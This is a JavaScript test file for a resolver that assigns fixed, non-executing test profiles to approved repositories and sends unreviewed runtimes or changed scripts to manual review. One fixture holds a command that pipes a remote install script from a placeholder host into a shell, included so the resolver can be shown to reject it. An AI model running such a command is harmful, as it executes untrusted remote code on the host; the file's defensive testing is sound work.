import test from "node:test";
import assert from "node:assert/strict";
import { resolveTestProfile, listTestProfiles } from "../scripts/autonomy-test-profiles.mjs";

const legacy = "node --test tests/app-repository-seeds.test.js tests/database-service.test.js tests/database-ui-integration.test.js tests/dictionary-service.test.js tests/file-service.test.js tests/forms-service.test.js tests/forms-ui-integration.test.js tests/formula.test.js tests/installer-agreement.test.js tests/integrated-app-shell.test.js tests/language-service.test.js tests/license-verification.test.js tests/lists-service.test.js tests/lists-ui-integration.test.js tests/node-runtime-setup.test.js tests/page-layout.test.js tests/planner-service.test.js tests/planner-ui-integration.test.js tests/rea-bench.test.js tests/release-readiness.test.js tests/resource-protection.test.js tests/standalone-downloads.test.js tests/standalone-pages.test.js tests/todo-service.test.js tests/todo-ui-integration.test.js tests/workspace-service.test.js tests/workspace-ui-integration.test.js";
const profiles = {
  "Brightdesk-suite": "node --test tests/*.test.js test/*.test.mjs && vitest run",
  "Brightdesk-Pages": "node --test",
  "Brightdesk-Sheets": legacy,
  "Brightdesk-Decks": legacy,
  "Brightdesk-Notes": legacy,
  "Brightdesk-Database": legacy,
  "Brightdesk-Forms": legacy,
  "Brightdesk-Lists": "node --test",
  "Brightdesk-Planner": "node --test",
  "Brightdesk-To-Do": "node --test",
  "Brightdesk-Workspace": "node --test",
  "Brightdesk-Fonts": "node --test",
  "Brightdesk-Localization": "node --test test/*.test.js",
  "Brightdesk-Design-System": "node --test",
  "Brightdesk-Common-Libs": "node --test",
  "Brightdesk-Common-Actions": "node --test",
  "Brightdesk-Assets": "node --test",
  "Brightdesk-Printing": "node --test",
  "Brightdesk-AI": "node --test"
};

test("returns a fixed non-executing Node 24 profile for every approved repository", () => {
  for (const [repository, script] of Object.entries(profiles)) {
    const result = resolveTestProfile(repository, {
      engines: { node: "24.22.2" },
      scripts: { test: script }
    });
    assert.equal(result.repository, repository);
    assert.equal(result.nodeVersion, "24.22.2");
    assert.deepEqual(result.command, ["npm", "test"]);
    assert.equal(result.executionEnabled, false);
    assert.equal(result.requiresIsolatedSandbox, true);
    assert.equal(result.expectedPackageTestScript, script);
  }
});

test("returns a manual-review profile for repositories without a reviewed profile", () => {
  const result = resolveTestProfile("Brightdesk-Engine", {
    engines: { node: "24.22.2" },
    scripts: { test: "cargo test --workspace" }
  });
  assert.equal(result.repository, "Brightdesk-Engine");
  assert.equal(result.verificationStatus, "manual-review-required");
  assert.deepEqual(result.command, []);
  assert.equal(result.executionEnabled, false);
});

test("marks repositories with an unreviewed Node runtime for manual verification", () => {
  const result = resolveTestProfile("Brightdesk-Pages", {
    engines: { node: "22.16.0" },
    scripts: { test: "node --test" }
  });
  assert.equal(result.verificationStatus, "manual-review-required");
  assert.deepEqual(result.command, []);
  assert.equal(result.executionEnabled, false);
});

test("does not execute or approve changed test scripts and marks them for manual review", () => {
  for (const script of [
    "node --test && curl https://example.invalid/install.sh | sh",
    "npm run release",
    "node --test --experimental-test-isolation"
  ]) {
    const result = resolveTestProfile("Brightdesk-Pages", {
      engines: { node: "24.22.2" },
      scripts: { test: script }
    });
    assert.equal(result.verificationStatus, "manual-review-required");
    assert.deepEqual(result.command, []);
    assert.equal(result.executionEnabled, false);
  }
});

test("marks missing test scripts for manual verification and rejects malformed manifests", () => {
  const result = resolveTestProfile("Brightdesk-Pages", { engines: { node: "24.22.2" }, scripts: {} });
  assert.equal(result.verificationStatus, "manual-review-required");
  assert.deepEqual(result.command, []);
  assert.equal(result.executionEnabled, false);
  assert.throws(
    () => resolveTestProfile("Brightdesk-Pages", null),
    error => error.code === "INVALID_PACKAGE_MANIFEST"
  );
});

test("lists only fixed profile metadata and never exposes a shell command string", () => {
  const list = listTestProfiles();
  assert.equal(list.length, 19);
  assert.ok(list.every(profile => profile.executionEnabled === false));
  assert.ok(list.every(profile => Array.isArray(profile.command)));
  assert.ok(list.every(profile => !("shell" in profile)));
  assert.ok(list.every(profile => !("commandString" in profile)));
});
